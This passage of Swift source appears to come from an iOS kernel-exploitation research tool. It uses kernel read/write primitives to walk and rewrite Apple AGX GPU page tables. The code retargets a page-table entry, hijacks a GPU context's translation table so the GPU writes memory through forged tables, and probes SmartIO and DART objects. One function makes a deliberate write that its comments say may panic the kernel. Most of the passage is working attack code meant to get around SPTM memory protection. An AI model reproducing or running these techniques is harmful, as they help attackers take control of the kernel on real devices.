                if pages != 0, pages < 0x100000, start != 0, ds_isvalid(virt) {
                    let r = PhysRange(start: start, virt: virt, pages: UInt64(pages))
                    out.append(r)
                }
                off += 0x18
            }
        }
        uatRangesCache = out
        return out
    }

    private func pa2va(_ pa: UInt64, _ ranges: [PhysRange]) -> UInt64? {
        if pa == 0 { return nil }
        for r in ranges {
            let span = r.pages << 14
            if pa >= r.start && pa < r.start &+ span {
                let va = r.virt &+ (pa - r.start)
                return isKernelPtr(va) ? va : nil
            }
        }
        return nil
    }

    /// One-shot, reversible DMA proof.
    ///
    /// Finds the live context by matching the A physical page against the
    /// marker, installs B's PTE into the unused 16 KB slot at `vaA + 0x10000`,
    /// then has the GPU store through that VA with the raw-address `wr64`
    /// kernel (so the Metal driver never sees the target VA and cannot
    /// overwrite the entry). Restores the slot and B's first word afterwards.
    private func agxUATRetarget(a: MTLBuffer, b: MTLBuffer,
                                vaA: UInt64, vaB: UInt64,
                                mA: UInt32, mB: UInt32,
                                queue: MTLCommandQueue,
                                wrPSO: MTLComputePipelineState) {
        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        emit("RT: start")
        let rt = kread64(K.uatPhysRangeGlobal &+ slide)
        guard isKernelPtr(rt) else { emit("RT: no range table"); return }
        var ranges: [PhysRange] = []
        var off = 0
        while off < 0x100 && ranges.count < 16 {
            let start = kread64(rt &+ UInt64(off))
            let virt = kread64(rt &+ UInt64(off + 8))
            let pages = UInt64(kread32(rt &+ UInt64(off + 0x10)))
            if start == 0 && virt == 0 && pages == 0 { break }
            if pages != 0 && pages < 0x100000 && start != 0 && isKernelPtr(virt) {
                ranges.append(PhysRange(start: start, virt: virt, pages: pages))
            }
            off += 0x18
        }
        let tb = kread64(K.uatRegionGlobals &+ slide &+ 0x10)
        guard isKernelPtr(tb) else { emit("RT: no TTBAT"); return }

        let want = (UInt64(mA) << 32) | UInt64(mA)
        let pc = (vaA >> 36) & 7
        let pd = (vaA >> 25) & 0x7ff
        let ptA = (vaA >> 14) & 0x7ff
        let ptB = (vaB >> 14) & 0x7ff
        let origB0 = b.contents().load(as: UInt64.self)

        for ctx in 0..<64 {
            let t0 = kread64(tb &+ UInt64(ctx * 16))
            if t0 == 0 { continue }
            let base0 = t0 & 0x0000_ffff_ffff_fffe
            guard let l1 = pa2va(base0, ranges) else { continue }
            let l1e = kread64(l1 &+ (pc &* 8))
            guard (l1e & 1) != 0 else { continue }
            guard let l2 = pa2va(l1e & 0x0000_ffff_ffff_c000, ranges) else { continue }
            let l2e = kread64(l2 &+ (pd &* 8))
            guard (l2e & 1) != 0 else { continue }
            guard let l3 = pa2va(l2e & 0x0000_ffff_ffff_c000, ranges) else { continue }
            let pteA = kread64(l3 &+ (ptA &* 8))
            guard (pteA & 1) != 0 else { continue }
            guard let paAv = pa2va(pteA & 0x0000_ffff_ffff_c000, ranges) else { continue }
            if kread64(paAv) != want { continue }

            let pteB = kread64(l3 &+ (ptB &* 8))
            guard (pteB & 1) != 0 else { emit("RT: live ctx \(ctx) but B PTE invalid"); return }
            let paB = pteB & 0x0000_ffff_ffff_c000
            emit(String(format: "RT: LIVE ctx=%d l3=0x%llx pteA=0x%llx pteB=0x%llx paB=0x%llx",
                        ctx, l3, pteA, pteB, paB))

            let vaT = vaA &+ 0x10000
            let ptT = (vaT >> 14) & 0x7ff
            let oldT = kread64(l3 &+ (ptT &* 8))
            emit(String(format: "RT: target va=0x%llx pt=%llu oldPTE=0x%llx", vaT, ptT, oldT))
            guard oldT == 0 else { emit("RT: target slot not empty; aborting"); return }

            let newT = (pteA & 0xffff_fc00_0000_3fff) | paB
            emit(String(format: "RT: installing newPTE=0x%llx (==pteB %@)",
                        newT, newT == pteB ? "yes" : "no"))
            ds_kwrite64(l3 &+ (ptT &* 8), newT)
            let chk = kread64(l3 &+ (ptT &* 8))
            emit(String(format: "RT: readback=0x%llx", chk))
            guard chk == newT else {
                emit("RT: write did not stick")
                ds_kwrite64(l3 &+ (ptT &* 8), oldT)
                return
            }

            if let cb = queue.makeCommandBuffer(), let enc = cb.makeComputeCommandEncoder() {
                enc.setComputePipelineState(wrPSO)
                enc.setBuffer(a, offset: 0, index: 0)
                var delta = Int64(0x10000)
                var val: UInt64 = 0xDEAD_BEEF_CAFE_BABE
                withUnsafeBytes(of: &delta) { raw in
                    enc.setBytes(raw.baseAddress!, length: 8, index: 1)
                }
                withUnsafeBytes(of: &val) { raw in
                    enc.setBytes(raw.baseAddress!, length: 8, index: 2)
                }
                enc.dispatchThreadgroups(MTLSize(width: 1, height: 1, depth: 1),
                                         threadsPerThreadgroup: MTLSize(width: 1, height: 1, depth: 1))
                enc.endEncoding()
                cb.commit()
                cb.waitUntilCompleted()
                emit("RT: wr64 status=\(cb.status.rawValue) err=\(cb.error?.localizedDescription ?? "none")")
            }

            let bq = b.contents().load(as: UInt64.self)
            emit(String(format: "RT: B[0..8]=0x%llx", bq))
            if bq == 0xDEAD_BEEF_CAFE_BABE {
                emit("RT: *** GPU DMA PROOF: GPU wrote through the retargeted PTE ***")
            } else {
                emit("RT: no DMA marker (TLB/page-walk cache or coherency)")
            }

            ds_kwrite64(l3 &+ (ptT &* 8), oldT)
            b.contents().storeBytes(of: origB0, as: UInt64.self)
            emit("RT: restored target PTE and B first word")
            return
        }
        emit("RT: no live context found")
    }

    /// TTBAT hijack test.
    ///
    /// `gpu-region-base` (the per-context TTBR table) is mapped by the kernel
    /// with `IOMemoryDescriptor` direction InOut, so it should be writable
    /// through the kernel VA even though the leaf UAT tables are read-only.
    ///
    /// Build a fake 3-level hierarchy in three Metal buffers whose physical
    /// pages are known from the walk, point the live context's TTBR0 at the
    /// first, and have the GPU write through a VA that only exists in the fake
    /// tables. A/B's old mappings are replicated so driver references stay
    /// valid. TTBAT is restored afterwards.
    private func agxUATHijack(a: MTLBuffer, b: MTLBuffer, c: MTLBuffer,
                              vaA: UInt64, vaB: UInt64, vaC: UInt64,
                              mA: UInt32, queue: MTLCommandQueue,
                              pso: MTLComputePipelineState,
                              wrPSO: MTLComputePipelineState) {
        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        emit("TTB: start")
        let rt = kread64(K.uatPhysRangeGlobal &+ slide)
        guard isKernelPtr(rt) else { emit("TTB: no range table"); return }
        var ranges: [PhysRange] = []
        var off = 0
        while off < 0x100 && ranges.count < 16 {
            let start = kread64(rt &+ UInt64(off))
            let virt = kread64(rt &+ UInt64(off + 8))
            let pages = UInt64(kread32(rt &+ UInt64(off + 0x10)))
            if start == 0 && virt == 0 && pages == 0 { break }
            if pages != 0 && pages < 0x100000 && start != 0 && isKernelPtr(virt) {
                ranges.append(PhysRange(start: start, virt: virt, pages: pages))
            }
            off += 0x18
        }
        let tb = kread64(K.uatRegionGlobals &+ slide &+ 0x10)
        guard isKernelPtr(tb) else { emit("TTB: no TTBAT"); return }

        // Writability check on an unused context slot (63). The active slot is
        // refreshed by the firmware on context switches, so a spare slot tells
        // us whether the mapping itself accepts writes.
        let spare = tb &+ UInt64(63 * 16)
        let spareOrig = kread64(spare)
        let spareMagic: UInt64 = (0x3f << 48) | 0x1000_0000 | 1
        ds_kwrite64(spare, spareMagic)
        let spareRead = kread64(spare)
        emit(String(format: "TTB: spare63 orig=0x%llx wrote=0x%llx read=0x%llx %@",
                    spareOrig, spareMagic, spareRead,
                    spareRead == spareMagic ? "STUCK" : "REVERTED"))
        ds_kwrite64(spare, spareOrig)

        let want = (UInt64(mA) << 32) | UInt64(mA)
        let pcA = (vaA >> 36) & 7
        let pdA = (vaA >> 25) & 0x7ff
        let ptA = (vaA >> 14) & 0x7ff
        let ptB = (vaB >> 14) & 0x7ff
        let ptC = (vaC >> 14) & 0x7ff
        let pcFake: UInt64 = 2
        let fakeVA: UInt64 = (pcFake << 36) | 0x2000

        for ctx in 0..<64 {
            let t0 = kread64(tb &+ UInt64(ctx * 16))
            if t0 == 0 { continue }
            let base0 = t0 & 0x0000_ffff_ffff_fffe
            guard let l1 = pa2va(base0, ranges) else { continue }
            let l1e = kread64(l1 &+ (pcA &* 8))
            guard (l1e & 1) != 0 else { continue }
            guard let l2 = pa2va(l1e & 0x0000_ffff_ffff_c000, ranges) else { continue }
            let l2e = kread64(l2 &+ (pdA &* 8))
            guard (l2e & 1) != 0 else { continue }
            guard let l3 = pa2va(l2e & 0x0000_ffff_ffff_c000, ranges) else { continue }
            let pteA = kread64(l3 &+ (ptA &* 8))
            guard (pteA & 1) != 0 else { continue }
            guard let paAv = pa2va(pteA & 0x0000_ffff_ffff_c000, ranges) else { continue }
            if kread64(paAv) != want { continue }

            let pteB = kread64(l3 &+ (ptB &* 8))
            let pteC = kread64(l3 &+ (ptC &* 8))
            guard (pteB & 1) != 0, (pteC & 1) != 0 else {
                emit("TTB: live ctx \(ctx) but B/C PTE invalid")
                return
            }
            let paA = pteA & 0x0000_ffff_ffff_c000
            let paB = pteB & 0x0000_ffff_ffff_c000
            let paC = pteC & 0x0000_ffff_ffff_c000
            emit(String(format: "TTB: LIVE ctx=%d pteA=0x%llx pteB=0x%llx pteC=0x%llx",
                        ctx, pteA, pteB, pteC))
            emit(String(format: "TTB: paA=0x%llx paB=0x%llx paC=0x%llx fakeVA=0x%llx",
                        paA, paB, paC, fakeVA))

            let tbl = pteA & 0xffff_fc00_0000_3fff
            let tabB = tbl | paB
            let tabC = tbl | paC
            memset(a.contents(), 0, 0x4000)
            memset(b.contents(), 0, 0x4000)
            memset(c.contents(), 0, 0x4000)
            let aw = a.contents().bindMemory(to: UInt64.self, capacity: 2048)
            let bw = b.contents().bindMemory(to: UInt64.self, capacity: 2048)
            let cw = c.contents().bindMemory(to: UInt64.self, capacity: 2048)
            aw[Int(pcA)] = tabB
            aw[Int(pcFake)] = tabB
            bw[0] = tabC
            bw[Int(pdA)] = tabC
            cw[0] = pteA
            cw[Int(ptA)] = pteA
            cw[Int(ptB)] = pteB
            emit(String(format: "TTB: A[%llu]=0x%llx A[%llu]=0x%llx B[0]=0x%llx B[%llu]=0x%llx C[0]=0x%llx C[%llu]=0x%llx C[%llu]=0x%llx",
                        pcA, tabB, pcFake, tabB, tabC, pdA, tabC, pteA, ptA, pteA, ptB, pteB))

            let slot = tb &+ UInt64(ctx * 16)
            let orig = kread64(slot)
            let asid = (orig >> 48) & 0xffff
            let newTTBR = (asid << 48) | (paA & 0x0000_ffff_ffff_ffff) | 1
            emit(String(format: "TTB: TTBAT slot=0x%llx orig=0x%llx new=0x%llx", slot, orig, newTTBR))

            func wrFake() -> UInt32 {
                if let cb = queue.makeCommandBuffer(), let enc = cb.makeComputeCommandEncoder() {
                    enc.setComputePipelineState(wrPSO)
                    enc.setBuffer(a, offset: 0, index: 0)
                    var delta = Int64(bitPattern: fakeVA &- vaA)
                    var val: UInt64 = 0xDEAD_BEEF_CAFE_BABE
                    withUnsafeBytes(of: &delta) { raw in
                        enc.setBytes(raw.baseAddress!, length: 8, index: 1)
                    }
                    withUnsafeBytes(of: &val) { raw in
                        enc.setBytes(raw.baseAddress!, length: 8, index: 2)
                    }
                    enc.dispatchThreadgroups(MTLSize(width: 1, height: 1, depth: 1),
                                             threadsPerThreadgroup: MTLSize(width: 1, height: 1, depth: 1))
                    enc.endEncoding()
                    cb.commit()
                    cb.waitUntilCompleted()
                    return UInt32(cb.status.rawValue)
                }
                return 0xffff_ffff
            }

            var proved = false
            for attempt in 0..<5 {
                ds_kwrite64(slot, newTTBR)
                let rb = kread64(slot)
                let st = wrFake()
                let h = a.contents().load(fromByteOffset: 0x2000, as: UInt64.self)
                emit(String(format: "TTB: attempt %d readback=0x%llx status=%u A[0x2000]=0x%llx",
                            attempt, rb, st, h))
                if h == 0xDEAD_BEEF_CAFE_BABE {
                    proved = true
                    break
                }
            }
            if proved {
                emit("TTB: *** GPU DMA PROOF via TTBAT hijack ***")
            } else {
                emit("TTB: no DMA marker (TTBAT reverted or TTBR not reloaded)")
            }

            ds_kwrite64(slot, orig)
            emit("TTB: restored TTBAT")
            return
        }
        emit("TTB: no live context found")
    }

    /// Read-only: scan the live context's TTBR1 (bit 39 = 1) tables for a 2 MB
    /// block mapping that covers one of the page-table pages we know by PA.
    /// The firmware maps the UAT pool in the GPU kernel half; a wr64 store
    /// through such a VA would update a PTE without SPTM.
    private func agxTTBR1Search(a: MTLBuffer, vaA: UInt64, mA: UInt32) {
        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        emit("T1: start")
        let rt = kread64(K.uatPhysRangeGlobal &+ slide)
        guard isKernelPtr(rt) else { emit("T1: no range table"); return }
        var ranges: [PhysRange] = []
        var off = 0
        while off < 0x100 && ranges.count < 16 {
            let start = kread64(rt &+ UInt64(off))
            let virt = kread64(rt &+ UInt64(off + 8))
            let pages = UInt64(kread32(rt &+ UInt64(off + 0x10)))
            if start == 0 && virt == 0 && pages == 0 { break }
            if pages != 0 && pages < 0x100000 && start != 0 && isKernelPtr(virt) {
                ranges.append(PhysRange(start: start, virt: virt, pages: pages))
            }
            off += 0x18
        }
        let tb = kread64(K.uatRegionGlobals &+ slide &+ 0x10)
        guard isKernelPtr(tb) else { emit("T1: no TTBAT"); return }

        let want = (UInt64(mA) << 32) | UInt64(mA)
        let pcA = (vaA >> 36) & 7
        let pdA = (vaA >> 25) & 0x7ff
        let ptA = (vaA >> 14) & 0x7ff

        for ctx in 0..<64 {
            let slot = tb &+ UInt64(ctx * 16)
            let t0 = kread64(slot)
            if t0 == 0 { continue }
            guard let l1 = pa2va(t0 & 0x0000_ffff_ffff_fffe, ranges) else { continue }
            let l1e = kread64(l1 &+ (pcA &* 8))
            guard (l1e & 1) != 0 else { continue }
            guard let l2 = pa2va(l1e & 0x0000_ffff_ffff_c000, ranges) else { continue }
            let l2e = kread64(l2 &+ (pdA &* 8))
            guard (l2e & 1) != 0 else { continue }
            let l3pa = l2e & 0x0000_ffff_ffff_c000
            guard let l3 = pa2va(l3pa, ranges) else { continue }
            let pteA = kread64(l3 &+ (ptA &* 8))
            guard (pteA & 1) != 0 else { continue }
            guard let paAv = pa2va(pteA & 0x0000_ffff_ffff_c000, ranges) else { continue }
            if kread64(paAv) != want { continue }

            emit(String(format: "T1: LIVE ctx=%d L3pa=0x%llx", ctx, l3pa))
            agxCtx0Scan(ranges: ranges, tb: tb, liveCtx: ctx,
                        l1pa: l1e & 0x0000_ffff_ffff_c000,
                        l2pa: l2e & 0x0000_ffff_ffff_c000,
                        l3pa: l3pa)
            let t1 = kread64(slot &+ 8)
            let base1 = t1 & 0x0000_ffff_ffff_fffe
            let base0s = t0 & 0x0000_ffff_ffff_fffe
            emit(String(format: "T1: ttbr0=0x%llx ttbr1=0x%llx", t0, t1))

            func scanBase(_ base: UInt64, _ bit39: UInt64, _ label: String) {
                guard let l1b = pa2va(base, ranges) else {
                    emit("T1: \(label) base not in table")
                    return
                }
                var found2 = false
                var tables2 = 0
                for pc in 0..<8 {
                    let e1 = kread64(l1b &+ UInt64(pc * 8))
                    guard (e1 & 1) != 0 else { continue }
                    guard let l2b = pa2va(e1 & 0x0000_ffff_ffff_c000, ranges) else { continue }
                    for pd in 0..<2048 {
                        let e2 = kread64(l2b &+ UInt64(pd * 8))
                        guard (e2 & 1) != 0 else { continue }
                        if (e2 & 2) != 0 {
                            tables2 += 1
                            if let l3b = pa2va(e2 & 0x0000_ffff_ffff_c000, ranges) {
                                for pt in 0..<2048 {
                                    let e3 = kread64(l3b &+ UInt64(pt * 8))
                                    guard (e3 & 1) != 0 else { continue }
                                    let pa = e3 & 0x0000_ffff_ffff_c000
                                    let va = (bit39 << 39) &+ (UInt64(pc) << 36)
                                        &+ (UInt64(pd) << 25) &+ (UInt64(pt) << 14)
                                    for (tag, target) in [("L3", l3pa), ("L2", l2e & 0x0000_ffff_ffff_c000),
                                                          ("L1", l1e & 0x0000_ffff_ffff_c000)] {
                                        if pa == target {
                                            emit(String(format: "T1: FOUND %@ %@ page va=0x%llx targetVA=0x%llx",
                                                        label, tag, va, va &+ 0x2000))
                                            found2 = true
                                        }
                                    }
                                }
                            }
                            continue
                        }
                        let pa = e2 & 0x0000_ffff_ffff_c000
                        let va = (bit39 << 39) &+ (UInt64(pc) << 36) &+ (UInt64(pd) << 25)
                        for (tag, target) in [("L3", l3pa), ("L2", l2e & 0x0000_ffff_ffff_c000),
                                              ("L1", l1e & 0x0000_ffff_ffff_c000)] {
                            if target >= pa && target < pa &+ 0x20_0000 {
                                emit(String(format: "T1: FOUND %@ %@ block va=0x%llx targetVA=0x%llx",
                                            label, tag, va, va &+ (target - pa)))
                                found2 = true
                            }
                        }
                    }
                }
                emit(String(format: "T1: %@ tables=%d blocks-found=%@", label, tables2, found2 ? "yes" : "no"))
            }
            scanBase(base1, 1, "TTBR1")
            scanBase(base0s, 0, "TTBR0")
            return
        }
        emit("T1: no live context")
    }

    /// Kernel/firmware context check: does ctx0 map the live context's L1/L2/L3
    /// page-table pages (2 MB blocks only, to stay fast)? Also scan the AGX
    /// user-client object for the live context id. Read-only.
    private func agxCtx0Scan(ranges: [PhysRange], tb: UInt64, liveCtx: Int,
                             l1pa: UInt64, l2pa: UInt64, l3pa: UInt64) {
        let t0 = kread64(tb)
        let t1 = kread64(tb &+ 8)
        emit(String(format: "C0: ctx0 ttbr0=0x%llx ttbr1=0x%llx", t0, t1))
        let targets: [(String, UInt64)] = [("L1", l1pa), ("L2", l2pa), ("L3", l3pa)]
        for (base, bit39, label) in [(t0 & 0x0000_ffff_ffff_fffe, UInt64(0), "C0.T0"),
                                     (t1 & 0x0000_ffff_ffff_fffe, UInt64(1), "C0.T1")] {
            guard base != 0, let l1b = pa2va(base, ranges) else {
                emit("C0: \(label) base invalid")
                continue
            }
            var found = false
            for pc in 0..<8 {
                let e1 = kread64(l1b &+ UInt64(pc * 8))
                guard (e1 & 1) != 0 else { continue }
                guard let l2b = pa2va(e1 & 0x0000_ffff_ffff_c000, ranges) else { continue }
                for pd in 0..<2048 {
                    let e2 = kread64(l2b &+ UInt64(pd * 8))
                    guard (e2 & 1) != 0, (e2 & 2) == 0 else { continue }
                    let pa = e2 & 0x0000_ffff_ffff_c000
                    let va = (bit39 << 39) &+ (UInt64(pc) << 36) &+ (UInt64(pd) << 25)
                    for (tag, target) in targets where target >= pa && target < pa &+ 0x20_0000 {
                        emit(String(format: "C0: FOUND %@ %@ block va=0x%llx targetVA=0x%llx",
                                    label, tag, va, va &+ (target - pa)))
                        found = true
                    }
                }
            }
            emit("C0: \(label) block-found=\(found)")
        }

        var gpuVA: UInt64 = 0, span: UInt64 = 0, objVA: UInt64 = 0
        var ac: UInt32 = 0
        guard agx_open_map(&gpuVA, &span, &objVA, &ac) != 0 else {
            emit("C0: agx_open_map failed")
            return
        }
        let uc = task_get_ipc_port_kobject(ds_get_our_task(), ac)
        emit(String(format: "C0: userclient=0x%llx", uc))
        if isKernelPtr(uc) {
            for off in stride(from: 0, to: 0x400, by: 4) {
                let v = kread32(uc &+ UInt64(off))
                if Int(v) == liveCtx {
                    emit(String(format: "C0: uc+0x%x u32=0x%x (live ctx)", off, v))
                }
            }
        }
        agx_close(ac)
    }

    /// Read-only SmartIO probe: resolve AppleSmartIO/AppleSmartIO2 and dump the
    /// ivars that may point at the RTBuddy endpoint and loaded firmware.
    private func smartIOProbe() {
        emit("SIO: start")
        guard loadIOKit() else { emit("SIO: no IOKit"); return }
        let names = ["AppleSmartIO2", "AppleSmartIO", "AppleA7IOP-ASCWrap-v6", "AppleA7IOP",
                     "ASIOKit", "RTBuddyFirmwareService", "RTBuddyFirmwareBundle", "RTBuddy"]
        let offs: [(String, UInt64)] = [("+0x10", 0x10), ("+0x18", 0x18), ("+0x28", 0x28),
                                        ("+0x90", 0x90), ("+0x98", 0x98), ("+0xa0", 0xa0),
                                        ("+0xa8", 0xa8), ("+0x838", 0x838), ("+0x850", 0x850)]
        for name in names {
            guard let m = name.withCString({ ioServiceMatching?($0) }) else { continue }
            let svc = ioServiceGetMatchingService?(0, m) ?? 0
            emit(String(format: "SIO: %@ service=0x%x", name, svc))
            if svc == 0 { continue }
            let kobj = task_get_ipc_port_kobject(ds_get_our_task(), svc)
            emit(String(format: "SIO: %@ kobj=0x%llx", name, kobj))
            guard plausibleKernelVA(kobj) else { continue }
            dumpWords(kobj, 0x80, label: "SIO.\(name)")
            for (tag, off) in offs {
                let p = ds_kreadptr(kobj &+ off)
                emit(String(format: "SIO: %@%@=0x%llx", name, tag, p))
                if plausibleKernelVA(p) {
                    let hdr = kread32(p)
                    emit(String(format: "SIO: %@%@[0]=0x%x", name, tag, hdr))
                    if hdr == 0xfeedfacf || hdr == 0xcffaedfe {
                        emit("SIO: \(name)\(tag) MACH-O header")
                    }
                    dumpWords(p, 0x40, label: "SIO.\(name)\(tag)")
                    if name == "AppleSmartIO" && tag == "+0x98" {
                        for (t2, o2) in [("+0x10", UInt64(0x10)), ("+0x18", 0x18),
                                         ("+0x20", 0x20), ("+0x28", 0x28),
                                         ("+0x30", 0x30), ("+0x38", 0x38)] {
                            let q = ds_kreadptr(p &+ o2)
                            emit(String(format: "SIO: ep%@=0x%llx", t2, q))
                            if plausibleKernelVA(q) {
                                dumpWords(q, 0x40, label: "SIO.ep\(t2)")
                            }
                        }
                    }
                }
            }
        }
        emit("SIO: done")
    }

    /// Follow only the first two AP pointers of the SmartIO endpoint segment
    /// object (ep+0x10), which are the firmware-segment kernel mappings.
    /// Deliberately does not walk the whole array (that reads stale qwords).
    private func smartIOFirmwareSegments() {
        emit("SEG: start")
        guard loadIOKit(), let m = "AppleSmartIO".withCString({ ioServiceMatching?($0) }) else {
            emit("SEG: no IOKit"); return
        }
        let svc = ioServiceGetMatchingService?(0, m) ?? 0
        guard svc != 0 else { emit("SEG: no service"); return }
        let kobj = task_get_ipc_port_kobject(ds_get_our_task(), svc)
        guard plausibleKernelVA(kobj) else { emit("SEG: bad kobj"); return }
        let ep = ds_kreadptr(kobj &+ 0x98)
        emit(String(format: "SEG: ep=0x%llx", ep))
        guard plausibleKernelVA(ep) else { return }
        let segobj = ds_kreadptr(ep &+ 0x10)
        emit(String(format: "SEG: segobj=0x%llx", segobj))
        guard plausibleKernelVA(segobj) else { return }
        // Only the first 0x40 bytes of the segment object (two 16-byte entries).
        for k in 0..<8 {
            let q = kread64(segobj &+ UInt64(k * 8))
            emit(String(format: "SEG: seg[%d]=0x%llx", k, q))
        }
        for idx in [0, 4] {
            let ap = kread64(segobj &+ UInt64(idx * 8))
            emit(String(format: "SEG: ap[%d]=0x%llx", idx, ap))
            // These values came from a live kernel object; read one qword
            // directly (isKernelPtr rejects the 0xffffffde... heap range).
            if plausibleKernelVA(ap) {
                rawDumpWords(ap, 0x40, label: "SEG.ap[\(idx)]")
                // B40 showed {IOVA, 0, physmap-KVA, 0}: follow the KVA for
                // 0x20 bytes. This is the AP view of the SIO DMA buffer.
                let kva = kread64(ap &+ 0x10)
                emit(String(format: "SEG: ap[%d].kva=0x%llx", idx, kva))
                if kva >= 0xffff_fff0_0000_0000 {
                    rawDumpWords(kva, 0x20, label: "SEG.kva[\(idx)]")
                }
            }
        }
        emit(String(format: "SEG: slide=0x%llx kobjv=0x%llx epv=0x%llx segv=0x%llx",
                    ds_get_kernel_slide(), ds_kreadptr(kobj), ds_kreadptr(ep), ds_kreadptr(segobj)))
        emit("SEG: done")
    }

    /// Locate the AppleT8110DART services and dump the SIO DART's instance
    /// array / page-table VAs. Layout recovered from the kext:
    ///   +0x9b4 u32 instance count
    ///   +0xc50     IODARTVMAllocator*
    ///   +0xc90/94  page-table geometry
    ///   +0xc98     instance_t[] (stride 0x20); +0x10 = page-table KVA
    /// Ends with one no-op PTE write to test whether EL1 can write the table
    /// (SPTM-managed DART tables are expected to fault).
    private func smartIODARTRoute() {
        emit("DART: start")
        guard loadIOKit() else { emit("DART: no IOKit"); return }
        guard let m = "AppleT8110DART".withCString({ ioServiceMatching?($0) }),
              let getServices = ioServiceGetMatchingServices else {
            emit("DART: no iterator fn"); return
        }
        var iter: UInt32 = 0
        guard getServices(0, m, &iter) == 0 else { emit("DART: iterator failed"); return }
        var seen = 0
        dartCandidates.removeAll()
        while seen < 64 {
            let svc = ioIteratorNext?(iter) ?? 0
            if svc == 0 { break }
            seen += 1
            var nameBuf = [CChar](repeating: 0, count: 128)
            _ = ioRegistryEntryGetName?(svc, &nameBuf)
            let name = nameBuf.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
            var pathBuf = [CChar](repeating: 0, count: 512)
            _ = "IOService".withCString { plane in
                ioRegistryEntryGetPath?(svc, plane, &pathBuf)
            }
            let path = pathBuf.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
            let kobj = task_get_ipc_port_kobject(ds_get_our_task(), svc)
            emit(String(format: "DART: svc=0x%x %@ path=%@ kobj=0x%llx", svc, name, path, kobj))
            if plausibleKernelVA(kobj) {
                let vptr = ds_kreadptr(kobj)
                let expected = 0xffff_fff0_07d6_32d8 &+ ds_get_kernel_slide()
                emit(String(format: "DART: vptr=0x%llx expected=0x%llx %@", vptr, expected,
                            vptr == expected ? "MATCH" : "MISMATCH"))
                guard vptr == expected else { _ = ioObjectRelease?(svc); continue }
                let ninst = kread32(kobj &+ 0x9b4)
                let arr = kread64(kobj &+ 0xc98)
                let alloc = kread64(kobj &+ 0xc50)
                let c90 = kread32(kobj &+ 0xc90)
                let c94 = kread32(kobj &+ 0xc94)
                emit(String(format: "DART: ninst=0x%x arr=0x%llx alloc=0x%llx c90=0x%x c94=0x%x",
                            ninst, arr, alloc, c90, c94))
                if plausibleKernelVA(arr) && ninst > 0 && ninst < 64 {
                    for i in 0..<Int(ninst) {
                        let base = arr &+ UInt64(i * 0x20)
                        let f0 = kread64(base)
                        let f1 = kread64(base &+ 8)
                        let pt = kread64(base &+ 0x10)
                        let f3 = kread64(base &+ 0x18)
                        emit(String(format: "DART: i%d [0]=0x%llx [8]=0x%llx pt=0x%llx [18]=0x%llx",
                                    i, f0, f1, pt, f3))
                        if plausibleKernelVA(pt) {
                            rawDumpWords(pt, 0x40, label: "DART.pt\(i)")
                            if name.contains("sio") { dartCandidates.append(pt) }
                        }
                    }
                }
            }
            _ = ioObjectRelease?(svc)
        }
        _ = ioObjectRelease?(iter)
        emit("DART: done services=\(seen) sioTables=\(dartCandidates.count)")
    }

    /// Final, deliberate write test: a no-op write to the first SIO DART
    /// page-table entry. If SPTM owns the tables this raises a
    /// write-permission fault (panic); all prior probe output is on disk.
    private func smartIODARTWriteTest() {
        for pt in dartCandidates {
            let orig = kread64(pt)
            if orig == 0 { continue }
            emit(String(format: "DART: no-op write pt=0x%llx orig=0x%llx", pt, orig))
            ds_kwrite64(pt, orig)
            let back = kread64(pt)
            emit(String(format: "DART: readback=0x%llx %@", back,
                        back == orig ? "STUCK" : "REVERTED"))
            break
        }
    }

    /// AppleASCWrapV6 is the SIO's ASC driver. Object size 0x1a8; vtable
    /// 0xfffffff007b32aa0 (from the class alloc constructor). +0x138 is the
    /// IOMapper passed to _dartMapiBootFirmware; +0xb0/+0x178/+0x188 are the
    /// preloaded-firmware descriptor fields.
    /// Ask the IORegistry for the SIO DT node and its driver class instead of
    /// guessing kext class names.
    /// +0x50 is ip_receiver (an ipc_space), not ip_kobject. Find the real
    /// ip_kobject by scanning the whole port for a field whose target's vptr
    /// equals a known kext vtable.
    /// Confirm the real kobject/vtable using a raw mask instead of xpaci.
    /// ipc_kobject_require_panic proves ip_kobject is at +0x50; IOKit vtables
    /// are pacda-signed, so canonicalize(raw) is the correct comparison.
    private func smartIOVptrConfirm() {
        emit("CONF: start")
        guard loadIOKit() else { emit("CONF: no IOKit"); return }
        let slide = ds_get_kernel_slide()
        let task = ds_get_our_task()
        let expSmart = 0xffff_fff0_07d5_92d0 &+ slide
        let expDart  = 0xffff_fff0_07d6_32d8 &+ slide
        let expAsc   = 0xffff_fff0_07b3_2aa0 &+ slide

        // AppleSmartIO
        if let m = "AppleSmartIO".withCString({ ioServiceMatching?($0) }) {
            let svc = ioServiceGetMatchingService?(0, m) ?? 0
            if svc != 0 {
                let port = task_get_ipc_port_object(task, svc)
                let kraw = kread64(port &+ 0x50)
                let kobj = canonicalize(kraw)
                let vp = canonicalize(kread64(kobj))
                emit(String(format: "CONF: SmartIO kraw=0x%llx kobj=0x%llx vp=0x%llx exp=0x%llx %@",
                            kraw, kobj, vp, expSmart, vp == expSmart ? "MATCH" : "MISMATCH"))
                if vp == expSmart {
                    for off in [UInt64(0x90), 0x98, 0xa0, 0xa8, 0x838, 0x850] {
                        let p = canonicalize(kread64(kobj &+ off))
                        emit(String(format: "CONF: SmartIO+0x%llx = 0x%llx", off, p))
                    }
                }
            }
        }

        // dart-sio AppleT8110DART
        if let m = "AppleT8110DART".withCString({ ioServiceMatching?($0) }),
           let getServices = ioServiceGetMatchingServices {
            var iter: UInt32 = 0
            if getServices(0, m, &iter) == 0 {
                var seen = 0
                while seen < 32 {
                    let svc = ioIteratorNext?(iter) ?? 0
                    if svc == 0 { break }
                    seen += 1
                    var pathBuf = [CChar](repeating: 0, count: 512)
                    _ = "IOService".withCString { plane in
                        ioRegistryEntryGetPath?(svc, plane, &pathBuf)
                    }
                    let path = pathBuf.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
                    if path.contains("dart-sio") {
                        let port = task_get_ipc_port_object(task, svc)
                        let kraw = kread64(port &+ 0x50)
                        let kobj = canonicalize(kraw)
                        let vp = canonicalize(kread64(kobj))
                        emit(String(format: "CONF: DART kraw=0x%llx kobj=0x%llx vp=0x%llx exp=0x%llx %@",
                                    kraw, kobj, vp, expDart, vp == expDart ? "MATCH" : "MISMATCH"))
                        if vp == expDart {
